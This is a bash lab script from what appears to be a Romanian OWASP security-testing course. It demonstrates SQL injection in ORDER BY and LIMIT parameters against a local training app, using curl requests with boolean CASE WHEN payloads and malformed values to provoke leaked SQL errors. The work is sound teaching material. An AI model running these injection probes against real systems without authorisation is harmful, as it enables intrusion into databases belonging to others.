#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 5 · ORDER BY și LIMIT: contextele care nu pot fi parametrizate
# ⚖️ Rulează DOAR pe laboratorul local FinPulse. BASE implicit: http://localhost:3000
# Payload-uri de DETECȚIE, non-distructive (fără DROP/UPDATE/DELETE); shell-ul din /exports este SIMULAT de laborator.
set -u
BASE="${BASE:-http://localhost:3000}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$HERE/../_lib.sh" ] && source "$HERE/../_lib.sh"
type login >/dev/null 2>&1 || login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
step() { printf 'qa@finpulse-lab:~$ %s\n' "$1"; eval "$1"; printf '\n'; }
type lab_reset >/dev/null 2>&1 && lab_reset
cd "$HERE"

step 'TOKEN=$(login alice@alpha.finpulse.test '\''Alpha#2026'\'')'
step 'F='\''if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'\'''
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G "$BASE/api/v1/transactions" --data-urlencode "sort=amount" --data-urlencode "order=asc" --data-urlencode "limit=5" -H "Authorization: Bearer $TOKEN"'
step 'jq "$F" /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G "$BASE/api/v1/transactions" --data-urlencode "sort=(CASE WHEN 1=1 THEN amount ELSE id END)" --data-urlencode "order=asc" --data-urlencode "limit=5" -H "Authorization: Bearer $TOKEN"'
step 'jq "$F" /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G "$BASE/api/v1/transactions" --data-urlencode "sort=(CASE WHEN 1=2 THEN amount ELSE id END)" --data-urlencode "order=asc" --data-urlencode "limit=5" -H "Authorization: Bearer $TOKEN"'
step 'jq "$F" /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G "$BASE/api/v1/transactions" --data-urlencode "sort=nonexistent" -H "Authorization: Bearer $TOKEN"'
step 'jq "$F" /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G "$BASE/api/v1/transactions" --data-urlencode "limit=abc" -H "Authorization: Bearer $TOKEN"'
step 'jq "$F" /tmp/fp.json'
